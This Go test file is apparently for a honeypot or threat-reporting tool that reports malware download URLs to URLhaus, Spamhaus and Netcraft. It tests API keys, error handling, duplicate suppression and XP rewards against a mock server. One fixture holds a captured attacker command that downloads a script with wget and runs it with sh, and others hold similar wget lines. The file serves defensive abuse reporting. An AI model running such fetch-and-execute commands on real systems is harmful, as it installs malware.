package main

import (
	"context"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"net/url"
	"strings"
	"testing"
	"time"
)

type shotServer struct {
	threats, spam, net int // status codes
	types              string
	got                []string // what was sent, path and body
	auth               []string
	listed, state      string
}

func shotServices(t *testing.T) *shotServer {
	s := &shotServer{threats: 200, spam: 200, net: 200, listed: "null", state: "processing",
		types: `[{"code":"phish","desc":"Phishing","type":"url"},{"code":"spam","desc":"Spam","type":"ip"},{"code":"attack","desc":"Attack","type":"ip"}]`}
	srv := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		s.auth = append(s.auth, r.Header.Get("Authorization"))
		if r.Method == http.MethodPost {
			raw, _ := io.ReadAll(r.Body)
			s.got = append(s.got, r.URL.Path+" "+string(raw))
		}
		switch r.URL.Path {
		case "/s/lookup/threats-types":
			w.WriteHeader(s.threats)
			io.WriteString(w, s.types)
		case "/s/submissions/add/ip":
			w.WriteHeader(s.spam)
			io.WriteString(w, map[int]string{200: `{"id":"abc"}`, 208: `{"status":208,"message":"submission already reported"}`, 401: `{"status":401,"message":"user is not authorized"}`, 400: `{"status":400,"message":"invalid IP address provided"}`}[s.spam])
		case "/s/submissions/list":
			io.WriteString(w, `[{"id":"zzz","listed":["DBL"],"last_check":"x"},{"id":"abc","listed":`+s.listed+`,"last_check":null}]`)
		case "/n/report/urls":
			w.WriteHeader(s.net)
			io.WriteString(w, map[int]string{200: `{"message":"Successfully reported","uuid":"u-1"}`, 400: `{"status":400,"error":"Bad request","details":[{"message":"captcha needed"}]}`}[s.net])
		case "/n/submission/u-1":
			io.WriteString(w, `{"state":"`+s.state+`"}`)
		default:
			t.Errorf("asked for %s", r.URL.Path)
		}
	}))
	t.Cleanup(srv.Close)
	t.Setenv("SPAMHAUS_API", srv.URL+"/s/")
	t.Setenv("NETCRAFT_API", srv.URL+"/n/")
	return s
}

func shotState(v downView, id string) string {
	for _, s := range v.Shots {
		if s.ID == id {
			return s.State
		}
	}
	return "?"
}

func TestTripleShot(t *testing.T) {
	list, sent, _ := listURLhaus(t)
	s := shotServices(t)
	b := urlBrain(t, "9.9.9.9", "cd /tmp; wget "+downURL+" -O x; sh x")
	ctx := context.Background()
	if v := downRow(t, b, downURL); shotState(v, "urlhaus") != "ready" || shotState(v, "spamhaus") != "off" || shotState(v, "netcraft") != "off" {
		t.Fatalf("at first: %+v", v.Shots)
	}
	if err := b.downShoot(ctx, downURL, "spamhaus"); err != errSpamKey || len(s.got) != 0 {
		t.Fatalf("without a key: %v", err)
	}
	if err := b.downShoot(ctx, downURL, "netcraft"); err != errNetMail || len(s.got) != 0 {
		t.Fatalf("without an email: %v", err)
	}
	b.cfg.SpamhausKey, b.cfg.NetcraftEmail = "spamkey-0123456789", "me@example.com"
	if err := b.downShoot(ctx, downURL, "spamhaus"); err != nil {
		t.Fatal(err)
	}
	if b.game().DownXP != decideXP {
		t.Errorf("the first report paid %d", b.game().DownXP)
	}
	xp := b.game().XP
	if err := b.downShoot(ctx, downURL, "netcraft"); err != nil {
		t.Fatal(err)
	}
	if err := b.downSend(ctx, downURL); err != nil || len(*sent) != 1 {
		t.Fatal(err, len(*sent))
	}
	if b.game().XP != xp {
		t.Errorf("more reports paid %d more", b.game().XP-xp)
	}
	if len(s.got) != 2 {
		t.Fatalf("sent %d", len(s.got))
	}
	var sp struct {
		Threat string `json:"threat_type"`
		Reason string
		Source struct{ Object string }
	}
	_ = json.Unmarshal([]byte(strings.SplitN(s.got[0], " ", 2)[1]), &sp)
	host, _ := url.Parse(downURL) // it has no malware type for addresses: the server's IP goes, as an attack
	if sp.Threat != "attack" || sp.Source.Object != host.Hostname() || !strings.HasSuffix(sp.Reason, " Full address: "+downURL) || !strings.Contains(sp.Reason, "run it at once") || strings.Contains(sp.Reason, "wget") || strings.Contains(sp.Reason, "9.9.9.9") {
		t.Errorf("Spamhaus got %+v", sp)
	}
	// Netcraft refuses a report without an email, and any field it does not know
	var nc map[string]any
	_ = json.Unmarshal([]byte(strings.SplitN(s.got[1], " ", 2)[1]), &nc)
	if len(nc) != 3 || nc["email"] != "me@example.com" || !strings.HasPrefix(sp.Reason, fmt.Sprint(nc["reason"])) || !strings.Contains(s.got[1], `"urls":[{"url":"`+downURL+`"}]`) {
		t.Errorf("Netcraft got %s", s.got[1])
	}
	if s.auth[0] != "Bearer spamkey-0123456789" || s.auth[len(s.auth)-1] != "" {
		t.Errorf("keys went out as %q", s.auth)
	}
	for _, to := range []string{"spamhaus", "netcraft"} { // never twice
		if b.downShoot(ctx, downURL, to) != errShot || len(s.got) != 2 {
			t.Errorf("%s twice", to)
		}
	}
	v := downRow(t, b, downURL)
	for _, x := range v.Shots {
		if x.State != "hit" {
			t.Errorf("%s: %s", x.ID, x.State)
		}
	}
	s.listed, s.state = `["DBL"]`, "malicious"
	b.downFollow(ctx, downURL)
	v = downRow(t, b, downURL)
	if v.Shots[1].Note != "listed in DBL" || v.Shots[2].Note != "malicious" {
		t.Errorf("after a while: %+v", v.Shots)
	}
	// the bounty comes when it goes dark
	won := b.game().DownXP
	list[downURL] = haus("online", "false", "null")
	b.downAsk(ctx, downURL)
	list[downURL] = haus("offline", "false", `"`+time.Now().UTC().Add(time.Minute).Format("2006-01-02 15:04:05")+` UTC"`)
	b.downAsk(ctx, downURL)
	if v = downRow(t, b, downURL); !v.Paid || b.game().DownXP-won != v.Worth || v.State != "down" {
		t.Errorf("paid %d of %d, %s", b.game().DownXP-won, v.Worth, v.State)
	}
}

func TestShotAtAListedAddress(t *testing.T) {
	list, _, _ := listURLhaus(t)
	s := shotServices(t)
	b := urlBrain(t, "9.9.9.9", "wget "+downURL)
	b.cfg.NetcraftEmail = "me@example.com"
	list[downURL] = haus("online", "false", "null")
	b.downAsk(context.Background(), downURL)
	v := downRow(t, b, downURL)
	if v.State != "known" || shotState(v, "urlhaus") != "known" || shotState(v, "netcraft") != "ready" {
		t.Fatalf("%s %+v", v.State, v.Shots)
	}
	if err := b.downShoot(context.Background(), downURL, "netcraft"); err != nil {
		t.Fatal(err)
	}
	if !strings.Contains(s.got[0], `"email":"me@example.com"`) || !strings.Contains(s.got[0], "URLhaus lists it as Mirai") {
		t.Error(s.got[0])
	}
	if v = downRow(t, b, downURL); v.State != "up" || v.Reported == "" {
		t.Errorf("not in play: %s", v.State)
	}
}

// Spamhaus has no type for a malware link: a server with a name cannot go there.
func TestSpamhausTakesOnlyIPs(t *testing.T) {
	listURLhaus(t)
	s := shotServices(t)
	const named = "http://files.example.com/x.sh"
	b := urlBrain(t, "9.9.9.9", "wget "+named)
	b.cfg.SpamhausKey, b.cfg.NetcraftEmail = "secret-key-1234567", "me@example.com"
	if v := downRow(t, b, named); shotState(v, "spamhaus") != "none" || shotState(v, "netcraft") != "ready" {
		t.Fatalf("%+v", v.Shots)
	}
	if err := b.downShoot(context.Background(), named, "spamhaus"); err != errSpamName || len(s.auth) != 0 {
		t.Errorf("%v, asked %d times", err, len(s.auth))
	}
	if err := b.downShoot(context.Background(), named, "netcraft"); err != nil {
		t.Error(err)
	}
}

func TestShotsThatDoNotGo(t *testing.T) {
	listURLhaus(t)
	s := shotServices(t)
	b := urlBrain(t, "9.9.9.9", "wget "+downURL)
	b.cfg.SpamhausKey, b.cfg.NetcraftEmail = "secret-key-1234567", "me@example.com"
	ctx := context.Background()
	for _, x := range []struct {
		threats, spam int
		types, want   string
	}{{401, 200, "{}", "accept the key"}, {200, 200, `[{"code":"spam","desc":"Spam","type":"ip"},{"code":"attack","desc":"Attack","type":"url"}]`, "no attack type"}, {200, 200, "<html>", "unreadable"}, {200, 401, s.types, "accept the key"}, {200, 400, s.types, "invalid IP"}} {
		b.spamThreat, s.threats, s.spam, s.types = "", x.threats, x.spam, x.types
		if err := b.downShoot(ctx, downURL, "spamhaus"); err == nil || !strings.Contains(err.Error(), x.want) || strings.Contains(err.Error(), "secret") {
			t.Errorf("%+v: %v", x, err)
		}
	}
	s.net = 400
	if err := b.downShoot(ctx, downURL, "netcraft"); err == nil || !strings.Contains(err.Error(), "captcha needed") {
		t.Error(err)
	}
	if v := downRow(t, b, downURL); v.Reported != "" || v.Decided != 0 || shotState(v, "netcraft") != "ready" {
		t.Errorf("a miss counted: %+v", v)
	}
	// told before: it knows, but it is not our report
	s.spam = 208
	if err := b.downShoot(ctx, downURL, "spamhaus"); err != nil {
		t.Fatal(err)
	}
	if v := downRow(t, b, downURL); v.Reported != "" || shotState(v, "spamhaus") != "known" {
		t.Errorf("already known: %+v", v.Shots)
	}
	n := len(s.got)
	if b.downShoot(ctx, downURL, "elsewhere") == nil || b.downShoot(ctx, "http://never.example.net/x", "netcraft") != errLabGone {
		t.Error("anything goes")
	}
	b.S.URLInfo[downURL].Skip = "x"
	if b.downShoot(ctx, downURL, "netcraft") != errShot {
		t.Error("one set aside went out")
	}
	b.S.URLInfo[downURL].Skip, b.S.URLInfo[downURL].Used = "", time.Now().Add(-72*time.Hour).UTC().Format(time.RFC3339)
	if b.downShoot(ctx, downURL, "netcraft") != errShot {
		t.Error("an old one went out")
	}
	b.downAuto(true) // and nothing by itself
	b.S.URLInfo[downURL].Used = time.Now().UTC().Format(time.RFC3339)
	for i := 0; i < 5; i++ {
		b.downTick(ctx, time.Now().Add(time.Duration(i)*25*time.Hour))
	}
	if len(s.got) != n {
		t.Error("something was sent without a click")
	}
}
